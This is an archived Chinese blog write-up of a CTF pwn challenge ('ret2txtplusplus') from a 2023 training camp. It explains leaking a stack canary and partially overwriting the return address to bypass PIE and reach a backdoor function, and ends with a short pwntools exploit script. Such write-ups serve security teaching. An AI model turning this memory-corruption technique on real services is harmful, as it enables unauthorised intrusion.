---
title: 赛博协会训练营 - ret2txtplusplus
author: RocketDev
blog_name: RocketDevlog
blog_url: https://rocketma.dev/
source_url: https://rocketma.dev/2023/09/16/ret2txtpp
published_at: '2023-09-16'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- CTF
- pwn
- noob
summary: Explore pwn blogs from here
license: 版权归原作者所有
content_hash: sha256:8b60ff36513dfcfabe0328efe6c7d1858e0cf45bdbfdec989f871bea7a3b6c1a
---

> **原文标题**：赛博协会训练营 - ret2txtplusplus
> **作者 / 博客**：RocketDev（[RocketDevlog](https://rocketma.dev/)）
> **原文链接**：<https://rocketma.dev/2023/09/16/ret2txtpp>
> **发布日期**：2023-09-16 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

from cbctf starter 2023

## 文件分析

下载`ret2txtpp`, 保护全开
ghidra分析为64位程序

## 解题思路

总体思路和上一题一致，但是加了pie，但我们又没法获取
不过这次在vuln函数中运行，那么只要改掉最后2个字节就可以跳转到`back_door`（本来是跳转到main）
~~如果rsp & 0xf != 0就没辙了~~

注意最后不能用sendline，因为会多填充一个\n导致地址错误
查看pwntools源码，发现send后会flush，也可以结束读取

## EXPLOIT

```iseeu
from pwn import *
sh = remote(???, 10015)
sh.sendline(b'0'*0x17 + b'.')
sh.recvuntil(b'.\n')
canary = u64(b'\0' + sh.recvline()[:7])
sh.send(b'0'*0x18 + p64(canary) + b'0'*8 + p16(0x08f4))
sh.interactive()
```

Done.
